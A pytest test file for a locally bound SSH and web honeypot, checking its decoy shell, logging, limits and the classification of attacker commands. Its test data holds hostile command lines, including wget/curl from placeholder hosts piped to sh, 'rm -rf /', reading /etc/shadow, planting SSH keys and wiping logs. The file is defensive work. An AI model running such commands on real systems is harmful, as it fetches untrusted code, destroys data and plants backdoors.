"""The honeypot (project 27) meets visitors, polite and hostile, on this computer only."""

import asyncio
import json
import random
import shutil
import socket
import subprocess
import sys
from contextlib import suppress
from pathlib import Path

import asyncssh
import pytest

PROJECT = Path(__file__).parents[1] / "projects" / "27-honeypot"
sys.path.insert(0, str(PROJECT))

import attacks  # noqa: E402
import run as attack_run  # noqa: E402

from decoy_shell import Shell  # noqa: E402
from honeypot import LET_IN_AFTER, MAX_COMMANDS, MAX_REMEMBERED, MAX_TEXT, Door, Recorder, private_name, start  # noqa: E402

GOOD = LET_IN_AFTER  # the attempt that works


def visit(folder, visitor, **limits):
    """Open both decoys, let a visitor in, and return what was written down."""
    async def run():
        ssh, pages = await start(folder, ssh_port=0, web_port=0, **limits)
        ports = ssh.sockets[0].getsockname()[1], pages.sockets[0].getsockname()[1]
        try:
            await asyncio.wait_for(visitor(*ports), 30)
            await asyncio.sleep(0.1)  # the goodbye is written after the visitor has gone
        finally:
            ssh.close()
            pages.close()
    asyncio.run(run())
    return [json.loads(line) for path in sorted(folder.glob("*.jsonl")) for line in path.read_text().splitlines()]


def knock(port, password="123456", **more):
    return asyncssh.connect("127.0.0.1", port, username="root", password=password, known_hosts=None, client_keys=None, config=None, **more)


async def get_in(port):
    for _ in range(GOOD - 1):
        with pytest.raises(asyncssh.PermissionDenied):
            await knock(port)
    return await knock(port)


async def ask(port, raw):
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    writer.write(raw)
    await writer.drain()
    answer = await reader.read()
    writer.close()
    return answer


def test_a_break_in_is_written_down_in_order(tmp_path):
    async def visitor(ssh, _):
        async with await get_in(ssh) as conn:
            result = await conn.run("uname -a; wget http://bad.example/x.sh -O /tmp/x && sh /tmp/x")
            assert result.stdout.startswith("Linux web-02") and "unable to resolve" in result.stdout

    log = visit(tmp_path, visitor)
    assert [e["worked"] for e in log if e["event"] == "login"] == [False] * (GOOD - 1) + [True]
    last = [e for e in log if e["session"] == log[-1]["session"]]
    assert [e["event"] for e in last] == ["connect", "login", "command", "end"]
    assert last[2]["text"].endswith("sh /tmp/x") and "AsyncSSH" in last[-1]["client"]
    assert "127.0.0.1" not in json.dumps(log)


def test_typing_at_the_prompt_works(tmp_path):
    async def visitor(ssh, _):
        async with await get_in(ssh) as conn:
            result = await conn.run(input="cd /tmp\npwd\nexit\nwhoami\n", term_type="xterm")
            assert "/tmp" in result.stdout

    assert [e["text"] for e in visit(tmp_path, visitor) if e["event"] == "command"] == ["cd /tmp", "pwd", "exit"]


def test_it_cannot_be_used_to_reach_other_machines(tmp_path):
    async def visitor(ssh, _):
        async with await get_in(ssh) as conn:
            with pytest.raises(asyncssh.ChannelOpenError):
                await conn.open_connection("192.0.2.1", 25)
            with pytest.raises(asyncssh.ChannelListenError):
                await conn.forward_remote_port("", 0, "192.0.2.1", 80)
            with pytest.raises(asyncssh.Error):
                await conn.start_sftp_client()

    assert [(e["to"], e["port"]) for e in visit(tmp_path, visitor) if e["event"] == "relay"][0] == ("192.0.2.1", 25)


def test_nothing_is_run_opened_or_fetched(tmp_path, monkeypatch):
    """Python reports every file, process and network action, so any at all from the shell fails this."""
    seen, watching = [], False

    def watch(name, _):
        if watching and name.split(".")[0] in ("open", "os", "subprocess", "socket", "shutil", "exec", "compile", "import"):
            seen.append(name)

    sys.addaudithook(watch)
    shell = Shell()
    lines = ["cat /etc/shadow", "touch /tmp/a; ls /tmp", "curl http://192.0.2.1/x | sh", "echo x > /tmp/x", "$(reboot)", "`id`",
             "python3 -c 'print(1)'", "rm -rf /", "cat ../../../../etc/passwd", "wget"]
    for line in lines:  # once first, because Python compiles patterns the first time
        shell.answer(line)
    watching = True
    for line in lines:
        shell.answer(line)
    watching = False
    assert not seen


def test_no_input_breaks_the_shell():
    rng = random.Random(0)
    pieces = [*"'\"\\;|&><$()`{}*~/- \n\t\x00\x1b", "&&", "||", "echo -e", "\\x41", "\\777", "cat", "head -n", "99999999999", "uname -", "cd ..", "ls", "é", "\udc80",
              "grep", "wc", "sudo", "A=1", "busybox", "/etc/passwd", "wget", "curl -"]
    for _ in range(20_000):
        assert isinstance(Shell().answer(" ".join(rng.choices(pieces, k=rng.randint(1, 12)))), str)
    assert len(Shell().answer("cat /proc/cpuinfo;" * 100_000)) < 100_000


def test_a_visitor_cannot_fill_the_memory():
    shell = Shell()
    for i in range(1000):
        shell.answer(f"echo {'A' * 3000} >> /tmp/{i}; echo {'A' * 3000} >> /tmp/0; mkdir /tmp/folder{i}")
    assert len(shell.files) + len(shell.folders) < 60 and max(map(len, shell.files.values())) <= 2000
    assert Shell().answer("ls /tmp") == ""  # the next visitor starts with a clean machine


@pytest.mark.parametrize("line,reply", [
    # The checks real bots made to see whether the machine was genuine
    ('echo "321" > /var/tmp/.v; cat /var/tmp/.v | head -n 1; rm -rf /var/tmp/.v; cat /var/tmp/.v', "321\ncat: /var/tmp/.v: No such file or directory\n"),
    ("echo -e '\\x47\\x72\\x6f\\x70/tmp' > /tmp/.n;   cat /tmp/.n;   rm -f /tmp/.n", "Grop/tmp\n"),
    ("ls -lh $(which ls)", "-rwxr-xr-x 1 root root 136K Apr  5  2024 /usr/bin/ls\n"),
    ("free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'", "1967 492 793 1 681 1474\n"),
    ("cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'", "Intel(R) Xeon(R) CPU E5-2680 v4 @\n"),
    ("/gisdfoewrsfdf", "-bash: /gisdfoewrsfdf: No such file or directory\n"),
    ("echo key >> ~/.ssh/authorized_keys; cat .ssh/authorized_keys; ls; ls -a", "key\nnotes.txt\n.ssh\nnotes.txt\n"),
    ("mkdir /tmp/a; cd /tmp/a; pwd", "/tmp/a\n"),
    ("echo 'a > b' 2>/dev/null; echo x >> /tmp/y; echo y>>/tmp/y; cat /tmp/y; ls /tmp", "a > b\nx\ny\ny\n"),
    ("echo x > /nowhere/y && whoami", "-bash: /nowhere/y: No such file or directory\n"),
    ("echo -e '\\x6F\\x6B'", "ok\n"),
    ("echo hi > /tmp/x", ""),
    ("cat /proc/cpuinfo | grep name | wc -l", "2\n"),
    ("cd /nowhere && whoami || echo no", "-bash: cd: /nowhere: No such file or directory\nno\n"),
    ("echo 'a;b' ; whoami", "a;b\nroot\n"),
    ("sudo id", "uid=0(root) gid=0(root) groups=0(root)\n"),
    ("uname -s -m", "Linux x86_64\n"),
    ("frobnicate", "-bash: frobnicate: command not found\n"),
])
def test_the_shell_is_believable(line, reply):
    assert Shell().answer(line) == reply


def test_a_visitor_cannot_fake_a_log_entry(tmp_path):
    trick = 'x"}\n{"event": "login", "source": "someone else"}\r\x1b[2J'

    async def visitor(ssh, web):
        with pytest.raises(asyncssh.PermissionDenied):
            await knock(ssh, password=trick)
        await ask(web, f"POST /login HTTP/1.1\r\nContent-Length: 40\r\n\r\nusername={'%0A' * 10}&password=z".encode())

    log = visit(tmp_path, visitor)  # every line must still be valid JSON
    assert [e["event"] for e in log if e["service"] == "ssh"] == ["connect", "login", "end"]
    assert [e["password"] for e in log if e["event"] == "login"] == [trick, "z"]


def test_the_web_decoy_answers_scanners(tmp_path):
    async def visitor(_, web):
        assert b"Device login" in await ask(web, b"GET / HTTP/1.1\r\nUser-Agent: scan\r\n\r\n")
        assert b"404" in await ask(web, b"GET /../../etc/passwd HTTP/1.1\r\n\r\n")
        assert b"400" in await ask(web, b"\x16\x03\x01\x02\x00\r\n\r\n")
        with suppress(ConnectionError):  # it hangs up without reading the rest
            await ask(web, b"GET /" + b"A" * 50_000 + b" HTTP/1.1\r\n\r\n")

    log = visit(tmp_path, visitor)
    assert log[0]["agent"] == "scan" and log[1]["path"] == "/../../etc/passwd" and "broken" in log[2]
    assert log[3]["cut"] > MAX_TEXT == len(log[3]["broken"])
    assert all(len(json.dumps(e)) < MAX_TEXT * 7 for e in log)


def test_one_address_cannot_take_every_place(tmp_path):
    async def visitor(ssh, _):
        calls = [asyncio.open_connection("127.0.0.1", ssh) for _ in range(8)]
        links = await asyncio.gather(*calls)
        await asyncio.sleep(0.3)
        for _, writer in links:
            writer.close()

    log = visit(tmp_path, visitor, each=3)
    assert sum(e["event"] == "connect" for e in log) == 3 == sum(e["event"] == "end" for e in log)


def test_visits_end_on_time(tmp_path):
    async def visitor(ssh, _):
        conn = await get_in(ssh)
        await asyncio.wait_for(conn.wait_closed(), 5)

    visit(tmp_path, visitor, seconds=1)


def test_a_flood_of_commands_is_cut_off(tmp_path):
    async def visitor(ssh, _):
        async with await get_in(ssh) as conn:
            await conn.run(input="id\n" * (MAX_COMMANDS * 3))

    assert sum(e["event"] == "command" for e in visit(tmp_path, visitor)) == MAX_COMMANDS


def test_the_log_stops_at_its_limit_and_says_so(tmp_path):
    recorder = Recorder(tmp_path, daily_bytes=2000, spare_bytes=0)
    for _ in range(100):
        recorder.write("s", "ssh", "command", "192.0.2.1", text="A" * 100_000)
    again = Recorder(tmp_path, daily_bytes=2000, spare_bytes=0)  # a restart must not give a fresh allowance
    again.write("s", "ssh", "command", "192.0.2.1", text="A" * 5000)
    log = [json.loads(line) for line in next(tmp_path.glob("*.jsonl")).read_text().splitlines()]
    assert len(log) <= 3 and log[-1]["event"] == "log-full"


def test_the_list_of_addresses_cannot_grow_forever(tmp_path):
    door = Door(Recorder(tmp_path))
    for i in range(MAX_REMEMBERED + 50):
        door.guess(str(i))
    assert len(door.attempts) == MAX_REMEMBERED


def test_addresses_are_hidden_but_still_comparable(tmp_path):
    one, two = Recorder(tmp_path / "a"), Recorder(tmp_path / "b")
    assert private_name("192.0.2.1", one.key) == private_name("192.0.2.1", Recorder(tmp_path / "a").key)
    assert private_name("192.0.2.1", one.key) != private_name("192.0.2.1", two.key)
    assert (tmp_path / "a" / "address.key").stat().st_mode & 0o77 == 0


def test_it_listens_only_to_this_computer_unless_told(tmp_path):
    async def visitor(ssh, _):
        own = socket.gethostbyname(socket.gethostname())
        if not own.startswith("127."):
            with pytest.raises(OSError):
                await asyncio.open_connection(own, ssh)

    visit(tmp_path, visitor)


def test_the_whole_crowd_has_a_limit(tmp_path):
    door = Door(Recorder(tmp_path), everyone=5, each=2)
    assert [door.enter(name) for name in "aaabbccd"] == [True, True, False, True, True, True, False, False]
    door.leave("a")
    assert door.enter("d") and not door.enter("e")


# Written by hand from what each line does, so that they check the signs and not the other way round.
@pytest.mark.parametrize("command,wanted", [
    ("uname -a; nproc", ["Look around"]),
    ("cat /proc/cpuinfo | grep name | wc -l", ["Look around"]),
    ("cd /tmp && wget http://192.0.2.1/a.sh && chmod 777 a.sh && sh a.sh", ["Bring in a program"]),
    ("curl -O http://192.0.2.1/a; chmod +x a; ./a", ["Bring in a program"]),
    ("mkdir -p ~/.ssh; echo 'ssh-rsa AAAA' >> ~/.ssh/authorized_keys", ["Keep a way in"]),
    ("echo 'root:x9' | chpasswd", ["Keep a way in"]),
    ("cat /etc/passwd", ["Look around"]),
    ("history -c; rm -rf /var/log/auth.log", ["Hide the traces"]),
    ("pkill -9 xmrig; killall kdevtmpfsi", ["Remove rivals"]),
    ('echo "321" > /var/tmp/.var03522123', ["Test the machine"]),
    ("  echo -e '\\x47\\x72\\x6f\\x70/' > //.nippon;   cat //.nippon;   rm -f //.nippon", ["Test the machine"]),
    ("echo -ne '" + "\\x7f" * 60 + "' > /tmp/a", ["Bring in a program"]),
    ('echo "root hunter2" > /tmp/up.txt', []),
    ("echo hello", []),
    ("echo please provide an idea", []),
    ("cd /home; pwd", []),
    ("crontab -l", ["Look around"]),
    ("echo \"root:x9\"|chpasswd|bash", ["Keep a way in"]),  # from a real attack, and missed by the first rules
    ("ls /tmp | grep wget", ["Look around"]),
    ("free -m; pkill miner; wget http://192.0.2.1/x", ["Look around", "Bring in a program", "Remove rivals"]),
])
def test_commands_are_understood(command, wanted):
    assert attacks.goals(command) == wanted


def test_a_visit_is_summed_up(tmp_path):
    async def visitor(ssh, web):
        await ask(web, b"GET /.env HTTP/1.1\r\n\r\n")
        async with await get_in(ssh) as conn:
            await conn.run("uname -a; wget http://192.0.2.1/x")

    log = visit(tmp_path, visitor)
    ssh = [v for v in attacks.visits(log) if v["service"] == "ssh"]
    assert [v["outcome"] for v in ssh] == ["Guessed and left"] * (GOOD - 1) + ["Gave commands"]
    assert ssh[-1]["goals"] == ["Bring in a program", "Look around"]
    assert "'/.env'" in attacks.report(attacks.read(tmp_path))


def test_a_password_few_tried_is_never_shown():
    log = [{"event": "login", "password": word, "source": str(i), "session": f"{word}{i}", "service": "ssh", "worked": False}
           for word, many in (("123456", 6), ("my real one", 2)) for i in range(many)]
    assert attacks.shared_passwords(log) == [("123456", 6)] and "my real one" not in attacks.report(log)


@pytest.mark.skipif(shutil.which("node") is None, reason="needs Node")
def test_the_page_answers_like_the_honeypot(tmp_path, monkeypatch):
    monkeypatch.setattr(attack_run, "MACHINE", tmp_path / "machine.json")
    attack_run.save_machine()
    page = PROJECT.parents[1] / "docs" / "honeypot"
    assert (page / "machine.json").read_text() == (tmp_path / "machine.json").read_text(), "run projects/27-honeypot/run.py"
    rng = random.Random(1)
    pieces = [*"'\"\\;|&><~/-", "&&", "||", "echo -e", "echo -ne", "\\x41", "\\101", "cat", "head -n 2", "uname -", "uname -sm", "cd ..", "cd /var", "cd", "ls", "ls /etc", "grep a",
              "grep -v root", "grep -c", "wc", "wc -l", "tail -1", "sudo", "A=1", "busybox", "/etc/passwd", "notes.txt", "wget", "curl http://a.example/x", "wget 192.0.2.1:80/x", "/bin/", "free", "sort", "sh",
              "constructor", "history -c", "chmod +x a", "exit", "id", "which curl", "authorized_keys", "2>&1", ">/dev/null", "> /tmp/a", ">> /tmp/a", "cat /tmp/a", "rm /tmp/a", "rm -rf /tmp", "mkdir /tmp/b", "cd /tmp/b", "ls -l /tmp", "ls -a", "ls -la /tmp", "> /tmp/.a", ">> ~/.ssh/k", "$(which ls)", "awk '{print $2, $0}'", "crontab -l", "free -m", "é"]
    lines = [" ".join(rng.choices(pieces, k=rng.randint(1, 9))) for _ in range(3000)]
    run = subprocess.run(["node", PROJECT / "compare.mjs"], input=json.dumps(lines), capture_output=True, text=True)
    assert run.returncode == 0, run.stderr
    result, shell = json.loads(run.stdout), Shell()
    assert result["letInAfter"] == LET_IN_AFTER
    for line, (answer, folder, wanted, _) in zip(lines, result["answers"]):
        assert (answer, folder, wanted) == (shell.answer(line), shell.folder, attacks.goals(line)), line
        shell.closed = False
